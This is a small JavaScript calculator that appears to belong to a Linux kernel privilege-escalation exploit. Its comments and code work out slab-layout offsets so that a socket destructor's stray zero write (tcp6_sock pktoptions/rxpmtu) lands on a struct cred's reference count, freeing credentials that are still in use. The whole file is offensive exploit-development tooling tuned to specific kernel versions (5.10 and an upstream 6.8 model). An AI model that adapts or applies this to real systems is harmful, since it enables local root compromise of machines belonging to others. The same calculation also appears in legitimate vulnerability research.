// recompute trigger index pattern for 5.10 geometry:
// sock slab objects at 2496-byte stride; the destruct xchg writes 8 zero
// bytes at object+2464 (pktoptions). we need write_addr == cred_start so
// cred->usage (offset 0) is zeroed -> freed while held -> rebirth.
// cred stride = ALIGN(168, 64) = 192, objects at page+192*j (and a +32
// variant kept from upstream's empirically-validated model).
const S = 2496n;      // tcp6_sock size
const W = 2464n;      // pktoptions write offset
const W2 = 2472n;     // rxpmtu write offset
const PAGE = 4096n;
const STRIDE = 192n;

function solvable(offset, base) {
    const hits = [];
    for (let k = 0n; k < 32n; k++) {
        const write = (S * k + offset) % PAGE;
        if ((write - base) % STRIDE === 0n && write >= base) {
            hits.push({ k: Number(k), pageOff: Number(write), j: Number((write - base) / STRIDE) });
        }
    }
    return hits;
}

console.log('target usage@0, objects from 0 :', JSON.stringify(solvable(W, 0n)));
console.log('target usage@0, objects from 32:', JSON.stringify(solvable(W, 32n)));
console.log('target rxpmtu, objects from 0  :', JSON.stringify(solvable(W2, 0n)));
console.log('target rxpmtu, objects from 32 :', JSON.stringify(solvable(W2, 32n)));
// upstream sanity: their numbers with their cred model
const S6 = 2560n, W6 = 2528n;
const hits6 = [];
for (let k = 0n; k < 32n; k++) {
    const write = (S6 * k + W6) % PAGE;
    if ((write - 32n) % STRIDE === 0n && write >= 32n) hits6.push(Number(k));
}
console.log('upstream 6.8 model k hits      :', JSON.stringify(hits6));
